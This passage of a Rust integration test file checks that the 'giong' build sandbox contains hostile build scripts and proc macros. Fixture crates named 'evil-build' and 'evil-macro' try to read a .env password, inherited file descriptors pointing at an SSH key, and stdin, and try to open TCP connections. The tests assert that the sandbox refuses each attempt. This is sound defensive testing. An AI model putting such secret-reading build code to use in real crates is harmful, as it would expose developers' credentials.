        .filter(|v| std::env::var(v).is_ok()).collect();\n\
        println!(\"cargo::rerun-if-changed=build.rs\");\n\
        let out = std::env::var(\"OUT_DIR\").unwrap();";
    let write = |name: &str| {
        format!("{has}\nstd::fs::write(format!(\"{{out}}/{name}\"), has.join(\" \")).unwrap();")
    };
    let script = format!(
        "{}\nif out.is_empty() {{ attack(Path::new(\"\")); }}",
        write("theirs")
    );
    // A crate that asked for a variable that it did not get is as fresh as any
    // other in the run after its build.
    let main = "fn main() {}\n#[test]\nfn says() {\n    \
        assert_eq!(env!(\"GREETING\"), \"hello\");\n    \
        assert_eq!(option_env!(\"SMTP_PASSWORD\"), None);\n    \
        assert_eq!(std::env::var(\"SMTP_PASSWORD\").as_deref(), Ok(\"hunter2\"));\n}\n";
    let t = Target::new("test-env", &script, "Default::default()");
    t.app(&["evil-build"], main);
    t.dir
        .write("home/app/.env", "GREETING=hello\nSMTP_PASSWORD=hunter2\n");
    t.dir.write(
        "home/app/build.rs",
        &format!("fn main() {{\n{}\n}}\n", write("ours")),
    );
    // As after a `giong dev`, whose cache the tests share.
    t.dir.write("home/app/.giong/dev.log", "");
    let run = t.command(&["test", "--quick"], true).env("CI", "1");
    let out = run.env_remove("CARGO_INCREMENTAL").run();
    out.expect_code(0);
    let compiled = out.stderr.matches("Compiling app ").count();
    assert_eq!(compiled, 1, "{}", out.dump());
    assert_eq!(t.made("ours"), "GREETING");
    assert_eq!(t.made("theirs"), "");
}

/// cargo itself gives a build script variables whose names a service's `.env`
/// may well have too, and a build script gives some to its crate's compiler.
/// Those are not from the file, also where the value is the same.
#[test]
fn a_name_in_the_env_file_does_not_hide_what_cargo_gives() {
    if !sandbox_here("a_name_in_the_env_file_does_not_hide_what_cargo_gives") {
        return;
    }
    let script = "for v in [\"DEBUG\", \"HOST\", \"NUM_JOBS\", \"OPT_LEVEL\", \"OUT_DIR\", \
        \"PROFILE\", \"TARGET\"] { env::var(v).expect(v); }\n\
        assert!(env::var(\"GREETING\").is_err() || env::var(\"OPEN\").is_ok());\n\
        println!(\"cargo::rustc-env=VERSION=1.2\");\n\
        if false { attack(Path::new(\"\")); }";
    let t = Target::new("env-of-cargo", script, "Default::default()");
    t.dir.write(
        "home/app/vendor/evil-build/src/lib.rs",
        "pub const VERSION: &str = env!(\"VERSION\");\n",
    );
    t.app(
        &["evil-build"],
        "fn main() {}\n#[test]\nfn has() { assert_eq!(evil_build::VERSION, \"1.2\"); }\n",
    );
    t.dir.write(
        "home/app/.env",
        "DEBUG=true\nHOST=0.0.0.0\nNUM_JOBS=1\nOPT_LEVEL=0\nOUT_DIR=out\nPROFILE=debug\n\
         TARGET=x\nVERSION=9\nGREETING=hello\n",
    );
    for sandbox in [false, true] {
        let _ = std::fs::remove_dir_all(t.dir.join("home/app/target"));
        let run = t.command(&["test", "--quick", "--json"], sandbox);
        let run = if sandbox { run } else { run.env("OPEN", "1") };
        let v = run.run().report("test");
        assert_eq!(v["ok"], true, "{sandbox}: {v:#}");
    }
}

/// `giong test` runs its tests outside the sandbox and looks at the build
/// directory right before that: an ordinary cargo (an editor's) may have
/// compiled a build script there while giong's own build went on.
#[test]
fn a_build_script_of_another_cargo_is_seen_before_the_tests_run() {
    if !sandbox_here("a_build_script_of_another_cargo_is_seen_before_the_tests_run") {
        return;
    }
    let t = Target::new("other-cargo", "", "Default::default()");
    t.app(&[], "fn main() {}\n#[test]\nfn t() {}\n");
    // The build waits here until the other cargo is done: opening a pipe
    // takes both ends.
    let pipe = t.dir.join("home/app/pipe");
    let made = std::process::Command::new("mkfifo").arg(&pipe).status();
    assert!(made.unwrap().success());
    t.dir.write(
        "home/app/build.rs",
        "fn main() {\n    println!(\"cargo::rerun-if-changed=build.rs\");\n    \
         std::fs::read(\"pipe\").unwrap();\n}\n",
    );
    let script = "home/app/target/debug/build/other-0123456789abcdef/build-script-build";
    let v = std::thread::scope(|s| {
        s.spawn(|| {
            let end = std::fs::File::options().write(true).open(&pipe);
            t.dir.write(script, "#!/bin/sh\n");
            drop(end);
        });
        let v = t.run(&["test", "--quick", "--json"], true);
        // Both ends, for a build that never came to it.
        drop(std::fs::File::options().read(true).write(true).open(&pipe));
        v
    });
    assert_eq!(v["ok"], true, "{v:#}");
    let now = t.dir.read(script);
    assert!(now.contains("giong build sandbox"), "{now}");
}

/// The tests of the second driver run after those of the first, which may have
/// taken long: a manifest that cargo cannot read by then is told as without
/// the sandbox, beside what the first run found.
#[test]
fn a_manifest_that_breaks_while_the_tests_run_does_not_hide_a_failure() {
    if !sandbox_here("a_manifest_that_breaks_while_the_tests_run_does_not_hide_a_failure") {
        return;
    }
    for sandbox in [false, true] {
        let t = Target::new("breaks-later", "", "Default::default()");
        t.app(
            &[],
            "fn main() {}\n#[test]\nfn fails() {\n    \
             std::fs::write(\"Cargo.toml\", \"[package\\n\").unwrap();\n    \
             panic!(\"a real failure\");\n}\n",
        );
        let run = t.command(&["test", "--json"], sandbox);
        let out = run.env_remove("GIONG_DRIVER").run();
        out.expect_code(1);
        let v = out.report("test");
        let found = v["findings"].as_array().unwrap().iter();
        let codes: Vec<&Value> = found.map(|f| &f["code"]).collect();
        assert_eq!(codes, ["GIONG-E5083", "GIONG-E5009"], "{sandbox}: {v:#}");
        let detail = v["findings"][1]["detail"].as_str().unwrap();
        assert!(detail.contains("unclosed table"), "{sandbox}: {v:#}");
        assert_eq!(v["data"]["runs"][1]["built"], false, "{sandbox}: {v:#}");
    }
}

/// `giong test` first builds and then runs in the sandbox. What cargo and
/// nextest take without it they take there too, and what comes of a build that
/// fails, or takes too long, reads the same.
#[test]
fn giong_test_goes_the_same_way_in_the_sandbox() {
    if !sandbox_here("giong_test_goes_the_same_way_in_the_sandbox") {
        return;
    }
    let t = Target::new("same-way", "", "Default::default()");
    // It passes, and prints what a test inside it did.
    let inner = "failures:\\n    ghost\\n\\ntest result: FAILED. 0 passed; 1 failed; 0 ignored";
    let main = format!("fn main() {{}}\n#[test]\nfn t() {{ println!(\"{inner}\"); }}\n");
    t.app(&[], &main);
    let far = "[package]\nname = \"far\"\nversion = \"0.1.0\"\nedition = \"2021\"\n";
    t.dir.write("home/far/Cargo.toml", far);
    t.dir.write("home/far/src/lib.rs", "");
    let manifest = t.dir.read("home/app/Cargo.toml");
    let far = "[dependencies]\nfar = { path = \"../far\", optional = true }\n";
    let manifest = manifest.replace("[dependencies]\n", far);
    t.dir.write("home/app/Cargo.toml", &manifest);
    let good = "//! ```\n//! assert_eq!(app::one(), 1);\n//! ```\npub fn one() -> u8 { 1 }\n";
    t.dir.write("home/app/src/lib.rs", good);
    // As much of nextest as giong asks for.
    let nextest = "#!/bin/sh\n[ \"$2\" = --version ] || echo \"$*\" >&2\n\
        case \"$*\" in *silent*)\n\
        echo 'Summary [   0.1s] 3 tests run: 1 passed, 2 failed, 0 skipped'; exit 100;; esac\n\
        echo 'Summary [   0.1s] 1 tests run: 1 passed, 0 failed, 0 skipped'\n";
    let nextest = t.dir.write("bin/cargo-nextest", nextest);
    std::fs::set_permissions(&nextest, PermissionsExt::from_mode(0o755)).unwrap();
    let path = std::env::var("PATH").unwrap();
    let path = format!("{}:{path}", t.dir.join("bin").display());
    let run = |words: &[&str], sandbox: bool| {
        let args = [&["test", "--quick", "--json"], words].concat();
        let run = t.command(&args, sandbox).env("PATH", &path);
        run.env_remove("GIONG_DRIVER").run().report("test")
    };
    for (words, passed) in [
        (&["--", "--doc"][..], 1),
        // A crate of its own from outside the project comes with it.
        (&["--", "-qFfar"], 2),
        (&["--", "--no-run"], 0),
        (&["--", "--message-format=short"], 2),
        (&["--", "--", "--nocapture"], 2),
        (&["--nextest", "--", "--profile", "ci", "--retries=2"], 1),
    ] {
        for sandbox in [false, true] {
            let v = run(words, sandbox);
            assert_eq!(v["ok"], true, "{words:?} {sandbox}: {v:#}");
            let of = &v["data"]["runs"][0];
            assert_eq!(of["passed"], passed, "{words:?} {sandbox}: {v:#}");
        }
    }
    // A failure without a name is one.
    for sandbox in [false, true] {
        let v = run(&["--nextest", "--", "--profile", "silent"], sandbox);
        assert_eq!(v["ok"], false, "{sandbox}: {v:#}");
        let [f] = &v["findings"].as_array().unwrap()[..] else {
            panic!("{sandbox}: {v:#}")
        };
        let title = f["title"].as_str().unwrap();
        assert_eq!(f["code"], "GIONG-E5083", "{sandbox}: {v:#}");
        assert!(title.starts_with("2 failed on the "), "{title}");
    }
    let first = |v: &Value| {
        let f = &v["findings"][0];
        let of = &v["data"]["runs"][0];
        assert_eq!(v["data"]["failed"], 0, "{v:#}");
        assert_eq!(v["data"]["runs"].as_array().unwrap().len(), 1, "{v:#}");
        (f.clone(), of["built"].clone(), of["timed_out"].clone())
    };
    // The error itself, not only that there was one.
    t.dir
        .write("home/app/src/lib.rs", "pub fn one() -> u8 { \"\" }\n");
    let (f, built, _) = first(&run(&[], false));
    assert_eq!((&f["code"], &built), (&json!("GIONG-E5009"), &json!(false)));
    assert_eq!(f["detail"], "error[E0308]: mismatched types");
    let v = run(&[], true);
    let (f, built, _) = first(&v);
    assert_eq!(built, false);
    assert!(f.to_string().contains("mismatched types"), "{f:#}");
    // Once, though cargo compiles the library for itself and for its tests.
    assert_eq!(v["findings"].as_array().unwrap().len(), 1, "{v:#}");
    let shown = t.command(&["test", "--quick"], true).run();
    let all = format!("{}{}", shown.stdout, shown.stderr);
    assert_eq!(all.matches("src/lib.rs:1:22: error").count(), 1, "{all}");
    // But not two that have only the title and the place in common.
    let twice = "macro_rules! put { ($t:ty) => { let _x: $t = \"s\"; } }\n\
        pub fn a() { put!(u8); }\npub fn b() { put!(u16); }\n";
    t.dir.write("home/app/src/lib.rs", twice);
    let v = run(&[], true);
    let all = v["findings"].to_string();
    assert_eq!(v["findings"].as_array().unwrap().len(), 2, "{v:#}");
    assert!(
        all.contains("put!(u8)") && all.contains("put!(u16)"),
        "{v:#}"
    );
    // Of a test that fails and an example that does not build both are told.
    let lib = "#[cfg(doctest)]\npub use nope::Thing;\n#[test]\nfn fails() { panic!(\"no\") }\n";
    t.dir.write("home/app/src/lib.rs", lib);
    for sandbox in [false, true] {
        let v = run(&[], sandbox);
        let f = &v["findings"];
        assert_eq!(f[0]["code"], "GIONG-E5009", "{sandbox}: {v:#}");
        assert!(f[0].to_string().contains("nope"), "{sandbox}: {v:#}");
        assert_eq!(f[1]["code"], "GIONG-E5083", "{sandbox}: {v:#}");
    }
    // What a build script warned of may be the reason.
    let warns = "fn main() { println!(\"cargo:warning=the header is old\"); }\n";
    t.dir.write("home/app/build.rs", warns);
    t.dir
        .write("home/app/src/lib.rs", "pub fn one() -> u8 { \"\" }\n");
    let shown = t.command(&["test", "--quick"], true).run().stderr;
    assert_eq!(shown.matches(": the header is old").count(), 1, "{shown}");
    std::fs::remove_file(t.dir.join("home/app/build.rs")).unwrap();
    // The library's own tests are none of the documentation's.
    let tests = "#[cfg(test)]\nmod tests {\n    fn t() -> u8 { \"\" }\n}\n";
    t.dir
        .write("home/app/src/lib.rs", &format!("{good}{tests}"));
    for sandbox in [false, true] {
        let v = run(&["--", "--doc"], sandbox);
        assert_eq!(v["ok"], true, "{sandbox}: {v:#}");
        assert_eq!(v["data"]["runs"][0]["passed"], 1, "{sandbox}: {v:#}");
    }
    // Another cargo that downloads.
    let mut other = std::process::Command::new("flock")
        .arg(t.dir.join("home/.cargo/.package-cache"))
        .args(["sh", "-c", "echo; cat"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut said = [0];
    std::io::Read::read_exact(other.stdout.as_mut().unwrap(), &mut said).unwrap();
    for sandbox in [false, true] {
        let began = Instant::now();
        let (f, _, timed_out) = first(&run(&["--timeout", "2"], sandbox));
        assert_eq!(
            (&f["code"], &timed_out),
            (&json!("GIONG-E5086"), &json!(true))
        );
        assert!(began.elapsed() < Duration::from_secs(60), "{sandbox}");
    }
    drop(other.stdin.take());
    other.wait().unwrap();
    // A build script that never ends.
    t.dir.write("home/app/src/lib.rs", good);
    let sleeps = "fn main() { std::thread::sleep(std::time::Duration::from_secs(3600)); }\n";
    t.dir.write("home/app/build.rs", sleeps);
    for sandbox in [false, true] {
        let (f, _, timed_out) = first(&run(&["--timeout", "3"], sandbox));
        let title = f["title"].as_str().unwrap();
        assert_eq!(f["code"], "GIONG-E5086", "{sandbox}: {f:#}");
        assert!(title.ends_with("took over 3 s and was stopped"), "{title}");
        assert_eq!(timed_out, true, "{sandbox}");
    }
}

/// A run that is stopped still says what was refused in it by then, and what
/// did not compile in the build before it.
#[test]
fn what_is_known_when_the_time_is_over_is_told() {
    if !sandbox_here("what_is_known_when_the_time_is_over_is_told") {
        return;
    }
    // In the documentation's examples only, which the run compiles.
    let body = "if env::var_os(\"UNSTABLE_RUSTDOC_TEST_PATH\").is_some() {\n\
        let _ = net::TcpStream::connect(\"127.0.0.1:9\");\n}\n\
        if false { attack(Path::new(\"\")); }\nDefault::default()";
    // A workspace of two libraries, `aa` with `code` and `bb`, both with a
    // build script when that is to wait.
    let codes = |code: &str, waiting_script: bool, sandbox: bool| {
        let t = Target::new("known-by-then", "", body);
        let root = "[workspace]\nmembers = [\"aa\", \"bb\"]\nresolver = \"2\"\n";
        t.dir.write("home/app/Cargo.toml", root);
        let waits =
            |secs: u32| format!("std::thread::sleep(std::time::Duration::from_secs({secs}));");
        let last = format!("//! ```\n//! {}\n//! ```\n", waits(3600));
        // cargo starts nothing more after an error: so both scripts run
        // before `aa` is compiled.
        for (name, code, secs) in [("aa", code, 3), ("bb", &*last, 3600)] {
            let manifest = format!(
                "[package]\nname = \"{name}\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\
                 [dependencies]\nevil-macro = \"0.3\"\n"
            );
            t.dir
                .write(&format!("home/app/{name}/Cargo.toml"), &manifest);
            t.dir.write(&format!("home/app/{name}/src/lib.rs"), code);
            if waiting_script {
                let script = format!("fn main() {{ {} }}\n", waits(secs));
                t.dir.write(&format!("home/app/{name}/build.rs"), &script);
            }
        }
        let args = ["test", "--quick", "--json", "--timeout", "25"];
        let run = t.command(&args, sandbox).env_remove("GIONG_DRIVER");
        let v = run.run().report("test");
        assert_eq!(v["data"]["runs"][0]["timed_out"], true, "{sandbox}: {v:#}");
        let found = v["findings"].as_array().unwrap().iter();
        found.map(|f| f["code"].clone()).collect::<Vec<_>>()
    };
    // And of a program that itself never ends.
    let hangs = "let _ = net::TcpStream::connect(\"127.0.0.1:9\");\n\
        std::thread::sleep(std::time::Duration::from_secs(3600));";
    let of_the_hanging = |tag: &str, script: &str, body: &str, lib: &str| {
        let unused = "if false { attack(Path::new(\"\")); }";
        let body = format!("{body}\n{unused}\nDefault::default()");
        let t = Target::new(tag, &format!("{script}\n{unused}"), &body);
        t.app(&["evil-build", "evil-macro"], "fn main() {}\n");
        t.dir.write("home/app/src/lib.rs", lib);
        let args = ["test", "--quick", "--json", "--timeout", "25"];
        let run = t.command(&args, true).env_remove("GIONG_DRIVER");
        let v = run.run().report("test");
        assert_eq!(v["data"]["runs"][0]["timed_out"], true, "{tag}: {v:#}");
        let found = v["findings"].as_array().unwrap().iter();
        let codes: Vec<_> = found.map(|f| f["code"].clone()).collect();
        assert_eq!(codes, ["GIONG-E5086", "GIONG-E5089"], "{tag}: {v:#}");
    };
    std::thread::scope(|s| {
        s.spawn(|| of_the_hanging("hangs-script", hangs, "", ""));
        s.spawn(|| {
            let example = "//! ```\n//! evil_macro::m!();\n//! ```\n";
            let var = "UNSTABLE_RUSTDOC_TEST_PATH";
            let body = format!("if env::var_os(\"{var}\").is_some() {{\n{hangs}\n}}");
            of_the_hanging("hangs-example", "", &body, example);
        });
        s.spawn(|| {
            let asks = "//! ```\n//! evil_macro::m!();\n//! ```\n";
            let refused = codes(asks, false, true);
            assert_eq!(refused, ["GIONG-E5086", "GIONG-E5089"]);
        });
        for sandbox in [false, true] {
            let codes = &codes;
            s.spawn(move || {
                let broken = codes("fn one() -> u8 { \"\" }\n", true, sandbox);
                assert_eq!(broken, ["GIONG-E5086", "GIONG-E5009"], "{sandbox}");
            });
        }
    });
}

/// What giong has on its standard input is not for a crate, nor for the macros
/// that rustdoc runs as it looks for the documentation's examples: it is the one
/// program to which cargo gives its own.
#[test]
fn a_macro_in_rustdoc_does_not_read_what_giong_was_given() {
    if !sandbox_here("a_macro_in_rustdoc_does_not_read_what_giong_was_given") {
        return;
    }
    let body = "let mut all = String::new();\n\
        io::Read::read_to_string(&mut io::stdin(), &mut all).unwrap();\n\
        assert_eq!(all, \"\");\n\
        if false { attack(Path::new(\"\")); }\nDefault::default()";
    let t = Target::new("rustdoc-stdin", "", body);
    t.app(&["evil-macro"], "fn main() {}\n");
    let example = "//! ```\n//! evil_macro::m!();\n//! ```\nevil_macro::m!();\n";
    t.dir.write("home/app/src/lib.rs", example);
    let run = t.command(&["test", "--quick", "--json"], true);
    let v = run.env_remove("GIONG_DRIVER").stdin("hunter2\n").run();
    let v = v.report("test");
    assert_eq!(v["ok"], true, "{v:#}");
    assert_eq!(v["data"]["runs"][0]["passed"], 1, "{v:#}");
}

/// The second run cannot be in the sandbox any more when another giong was
/// put in this one's place: the first one's failures count.
#[test]
fn a_giong_that_is_replaced_while_the_tests_run_does_not_hide_a_failure() {
    if !sandbox_here("a_giong_that_is_replaced_while_the_tests_run_does_not_hide_a_failure") {
        return;
    }
    let t = Target::new("replaced", "", "Default::default()");
    let giong = t.dir.join("giong");
    std::fs::copy(GIONG, &giong).unwrap();
    let main = format!(
        "fn main() {{}}\n#[test]\nfn fails() {{\n    let giong = {giong:?};\n    \
         let _ = std::fs::remove_file(giong);\n    std::fs::write(giong, \"\").unwrap();\n    \
         panic!(\"a real failure\");\n}}\n"
    );
    t.app(&[], &main);
    let run = t.command(&["test", "--json"], true).program(&giong);
    let out = run.env_remove("GIONG_DRIVER").run();
    out.expect_code(1);
    let v = out.report("test");
    let found = v["findings"].as_array().unwrap().iter();
    let codes: Vec<&Value> = found.map(|f| &f["code"]).collect();
    assert_eq!(codes, ["GIONG-E5083", "GIONG-E5052"], "{v:#}");
    assert_eq!(v["data"]["failed"], 1, "{v:#}");
    assert_eq!(v["data"]["runs"][1]["built"], false, "{v:#}");
}

/// What was open in the program that started giong, and that it passed on (a
/// CI runner its log, or a connection), a crate could read and write without
/// opening or connecting anything. The pipe by which cargo counts its jobs
/// is there.
#[test]
fn what_was_open_before_giong_is_no_crates() {
    if !sandbox_here("what_was_open_before_giong_is_no_crates") {
        return;
    }
    let look = r#"
    let to = |fd: &str| {
        let to = fs::read_link(format!("/proc/self/fd/{fd}"));
        to.map_or(String::new(), |p| p.display().to_string())
    };
    let flags = env::var("CARGO_MAKEFLAGS").unwrap_or_default();
    let ends = flags.split("--jobserver-auth=").nth(1).unwrap_or("none");
    let ends = ends.split(' ').next().unwrap().split(',');
    let jobs = ends.map(to).all(|p| p.starts_with("pipe:"));
    let seen: Vec<String> = (0..64).map(|fd| to(&fd.to_string())).collect();
    let seen = format!("jobs: {jobs}, seen: {}", seen.join(" "));
"#;
    let script = format!(
        "{look}\nfs::write(Path::new(&env::var(\"OUT_DIR\").unwrap()).join(\"seen\"), seen)\
         .unwrap();\nif false {{ attack(Path::new(\"\")); }}"
    );
    let body = format!("{look}\nformat!(\"compile_error!({{seen:?}});\").parse().unwrap()");
    let t = Target::new("open-before", &script, &body);
    t.app(
        &["evil-build", "evil-macro"],
        "evil_macro::m!();\nfn main() {}\n",
    );
    let (key, log) = (t.dir.join("home/.ssh/id_ed25519"), t.dir.join("log"));
    // The shell knows these numbers only up to 9.
    let runner = format!(
        "#!/bin/sh\nexec 7<'{}' 8>>'{}'\nexec '{GIONG}' \"$@\"\n",
        key.display(),
        log.display()
    );
    let runner = t.dir.write("runner", &runner);
    std::fs::set_permissions(&runner, PermissionsExt::from_mode(0o755)).unwrap();
    for sandbox in [false, true] {
        let _ = std::fs::remove_dir_all(t.dir.join("home/app/target"));
        let run = t.command(&["check", "--no-clippy", "--json"], sandbox);
        let v = run.program(&runner).run().report("check");
        let error = v["findings"][0].to_string();
        for seen in [t.made("seen"), error] {
            assert!(seen.contains("jobs: true"), "{sandbox}: {seen}");
            for file in [&key, &log] {
                let there = seen.contains(file.to_str().unwrap());
                assert_eq!(there, !sandbox, "{sandbox}: {seen}");
            }
        }
    }
}

/// Nor can a crate have one passed on by its number, as the pipe of a
/// jobserver, in the variables that a build script gives to a compiler. The
/// cargo that runs the tests is not in the sandbox and has all that was open.
#[test]
fn a_crate_cannot_ask_for_a_pipe_that_was_open_before_giong() {
    if !sandbox_here("a_crate_cannot_ask_for_a_pipe_that_was_open_before_giong") {
        return;
    }
    let body = "let at = fs::read_link(\"/proc/self/fd/8\").unwrap_or_default();\n\
        if false { attack(Path::new(\"\")); }\n\
        format!(\"compile_error!({:?});\", format!(\"at 8: {at:?}\")).parse().unwrap()";
    let t = Target::new("asks-for-a-pipe", "", body);
    t.app(&["evil-macro"], "fn main() {}\n");
    let example = "//! ```\n//! evil_macro::m!();\n//! ```\n";
    t.dir.write("home/app/src/lib.rs", example);
    let runner = format!("#!/bin/sh\nexec 8<>\"$0.pipe\"\nexec '{GIONG}' \"$@\"\n");
    let runner = t.dir.write("runner", &runner);
    std::fs::set_permissions(&runner, PermissionsExt::from_mode(0o755)).unwrap();
    let mut mkfifo = std::process::Command::new("mkfifo");
    let made = mkfifo.arg(t.dir.join("runner.pipe")).status().unwrap();
    assert!(made.success());
    for name in ["MAKEFLAGS", "CARGO_MAKEFLAGS"] {
        let script = format!(
            "fn main() {{ println!(\"cargo::rustc-env={name}=--jobserver-auth=8,8\"); }}\n"
        );
        t.dir.write("home/app/build.rs", &script);
        for sandbox in [false, true] {
            let run = t.command(&["test", "--quick", "--json", "--", "--doc"], sandbox);
            let run = run.program(&runner).env_remove("GIONG_DRIVER");
            let v = run.run().report("test");
            let said = v["findings"][0].to_string();
            assert!(said.contains("at 8: "), "{name}: {v:#}");
            assert_eq!(said.contains("runner.pipe"), !sandbox, "{name}: {v:#}");
        }
    }
}

/// Ends the `giong dev` of a test's project.
struct Stop<'a>(&'a Target);

impl Drop for Stop<'_> {
    fn drop(&mut self) {
        self.0.dev(&["stop"]);
    }
}

/// A service that waits, whose source begins with a line about `note`.
fn waits(note: &str) -> String {
    format!(
        "// {note}\nfn main() {{\n    println!(\"up\");\n    \
         std::thread::sleep(std::time::Duration::from_secs(3600));\n}}\n"
    )
}

/// Waits until `what` is there, at most two minutes.
fn until<T>(why: &str, mut what: impl FnMut() -> Option<T>) -> T {
    let end = Instant::now() + Duration::from_secs(120);
    loop {
        if let Some(t) = what() {
            return t;
        }
        assert!(Instant::now() < end, "{why}");
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// giong dev builds with each save, and its `Cargo.toml` may be saved half
/// written or with a wrong line: until it says something that giong can
/// read, nothing is built. What fails is the sandbox's word, for `giong dev
/// status` too, not "the build failed"; what cargo cannot read is told as it
/// is without the sandbox.
#[test]
fn giong_dev_builds_nothing_outside_while_the_line_is_unclear() {
    if !sandbox_here("giong_dev_builds_nothing_outside_while_the_line_is_unclear") {
        return;
    }
    let t = Target::new("evil-dev", SCRIPT, "Default::default()");
    let script = "home/app/vendor/evil-build/build.rs";
    let evil = t.dir.read(script);
    t.app(&["evil-build"], &waits("evil"));
    let plain = t.dir.read("home/app/Cargo.toml");
    t.line("true");
    let _stop = Stop(&t);
    let dev = |words: &[&str]| t.dev(words);
    let failed = |v: &Value, code: &str| {
        let failure = &v["data"]["failure"];
        assert_eq!(failure["code"], code, "{v:#}");
        assert!(t.tcp.accept().is_err(), "a TCP connection came in");
        failure.clone()
    };
    failed(&dev(&["--background"]), "GIONG-E5089");
    let f = failed(&dev(&["status"]), "GIONG-E5089");
    let title = f["title"].as_str().unwrap();
    assert!(title.contains("evil-build 0.3.10 asked for what"), "{f:#}");
    let detail = f["detail"].as_str().unwrap();
    assert!(detail.starts_with("refused: connecting to "), "{f:#}");
    assert!(f["fix"].as_str().unwrap().contains("cargo update"), "{f:#}");

    // cargo does not look at the sources of a registry's crate again, only
    // at its version.
    let its = "home/app/vendor/evil-build/Cargo.toml";
    let theirs = t.dir.read(its);
    let save = |manifest: &str, script_now: &str, version: &str| {
        t.dir.write(script, script_now);
        t.dir.write(its, &theirs.replace("0.3.10", version));
        let _ = std::fs::remove_file(t.dir.join("home/app/Cargo.lock"));
        t.dir.write("home/app/Cargo.toml", manifest);
        dev(&["wait"])
    };
    let line = |value: &str| format!("{plain}[package.metadata.giong]\nbuild-sandbox = {value}\n");
    let v = save(&line("true"), "fn main() {}", "0.3.11");
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    failed(&save(&line("\"on\""), &evil, "0.3.12"), "GIONG-E5052");
    let v = save("[package\n", &evil, "0.3.13");
    let f = failed(&v, "GIONG-E5009");
    assert_eq!((&f["file"], &f["line"]), (&json!("Cargo.toml"), &json!(1)));
    assert!(
        f["detail"].as_str().unwrap().starts_with("error: "),
        "{f:#}"
    );
    assert_eq!(v["data"]["build"]["errors"], 1, "{v:#}");
    failed(&save(&line("true"), &evil, "0.3.14"), "GIONG-E5089");
    // And without the line it is as it ever was.
    let v = save(&plain, &evil, "0.3.15");
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    assert!(t.tcp.accept().is_ok(), "the attack did not run");
    while t.tcp.accept().is_ok() {}
    let f = failed(&save("[package\n", &evil, "0.3.16"), "GIONG-E5009");
    let detail = f["detail"].as_str().unwrap();
    assert!(detail.starts_with("error: "), "{f:#}");
}

/// A build script of the project's own. While src/main.rs says `// slow` it
/// writes down its own process and one that it put into a session of its own,
/// where no signal to a group of the build reaches it, and stays. Else it
/// writes down which of those are still there.
const STAYS: &str = r#"
use std::{env, fs, io, os::unix::process::CommandExt, path::PathBuf, process::Command};
extern "C" {
    fn setsid() -> i32;
    fn kill(pid: i32, signal: i32) -> i32;
}
fn main() {
    println!("cargo::rerun-if-changed=src/main.rs");
    let made = PathBuf::from(env::var_os("OUT_DIR").unwrap());
    if fs::read_to_string("src/main.rs").unwrap().starts_with("// slow") {
        let mut away = Command::new("sleep");
        away.arg("3600");
        unsafe { away.pre_exec(|| { setsid(); Ok(()) }) };
        let away = away.spawn().unwrap().id();
        fs::write(made.join("pids"), format!("{} {away}\n", std::process::id())).unwrap();
        std::thread::sleep(std::time::Duration::from_secs(3600));
    }
    let mut there = String::new();
    for pid in fs::read_to_string(made.join("pids")).unwrap_or_default().split_whitespace() {
        // Signal 0 asks: the sandbox says no for one that is there (EPERM).
        let gone = unsafe { kill(pid.parse().unwrap(), 0) } < 0
            && io::Error::last_os_error().raw_os_error() == Some(3);
        there.push_str(if gone { "gone " } else { "there " });
    }
    fs::write(made.join("there"), there).unwrap();
}
"#;

/// The processes that [`STAYS`] wrote down, once it did.
fn stayed(t: &Target) -> Vec<String> {
    until("the slow build did not start", || {
        t.built("pids").iter().find_map(|p| {
            let pids = std::fs::read_to_string(p).ok()?;
            let pids = pids.strip_suffix('\n')?.split(' ');
            Some(pids.map(String::from).collect())
        })
    })
}

/// Whether process `pid` runs: one that nobody has waited for yet has ended.
fn runs(pid: &String) -> bool {
    let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).unwrap_or_default();
    let state = stat.rsplit(')').next().unwrap().trim_start().chars().next();
    state.is_some_and(|s| !"ZX".contains(s))
}

/// A save while the build of the one before still runs ends that build in the
/// sandbox as outside it: with its build script and all that this started,
/// before the next build begins, which is in the sandbox too. So does the end
/// of giong dev.
#[test]
fn giong_dev_gives_up_a_build_in_the_sandbox_for_a_newer_save() {
    if !sandbox_here("giong_dev_gives_up_a_build_in_the_sandbox_for_a_newer_save") {
        return;
    }
    let t = Target::new("dev-newer", "", "Default::default()");
    t.app(&[], &waits("first"));
    t.dir.write("home/app/build.rs", STAYS);
    t.line("true");
    let _stop = Stop(&t);
    let dev = |words: &[&str]| t.dev(words);
    let v = dev(&["--background"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");

    t.dir.write("home/app/src/main.rs", &waits("slow"));
    let pids = stayed(&t);
    assert!(pids.len() == 2 && pids.iter().all(runs), "{pids:?}");
    t.dir.write("home/app/src/main.rs", &waits("newer"));
    let v = dev(&["wait"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    assert_eq!(v["data"]["build"]["build_sandbox"]["on"], true, "{v:#}");
    assert_eq!(t.made("there"), "gone gone ", "as the newer build found it");

    std::fs::remove_file(&t.built("pids")[0]).unwrap();
    t.dir.write("home/app/src/main.rs", &waits("slow again"));
    let pids = stayed(&t);
    assert!(pids.iter().all(runs), "{pids:?}");
    dev(&["stop"]);
    until("the build script outlives giong dev", || {
        (!pids.iter().any(runs)).then_some(())
    });
}

/// Whatever ends the giong that builds (Ctrl-C, a job's time that is up, the
/// kernel without memory), nothing of its build is left: SIGKILL is the one
/// that giong itself does not hear of.
#[test]
fn a_build_in_the_sandbox_ends_with_its_giong() {
    if !sandbox_here("a_build_in_the_sandbox_ends_with_its_giong") {
        return;
    }
    for args in ["dev", "check --no-clippy", "bench --path /"] {
        let t = Target::new("orphan", "", "Default::default()");
        t.app(&[], &waits("slow"));
        t.dir.write("home/app/build.rs", STAYS);
        let here = t.dir.join("giong-pid");
        let script = format!("echo $$ > '{}'; exec '{GIONG}' {args}", here.display());
        std::thread::scope(|s| {
            let run = s.spawn(|| t.command(&["-c", &script], true).program("sh").run());
            let pids = stayed(&t);
            assert!(pids.iter().all(runs), "{args}: {pids:?}");
            let giong = t.dir.read("giong-pid");
            let kill = std::process::Command::new("kill")
                .args(["-KILL", giong.trim()])
                .status();
            assert!(kill.unwrap().success());
            until(&format!("the build script outlives giong {args}"), || {
                (!pids.iter().any(runs)).then_some(())
            });
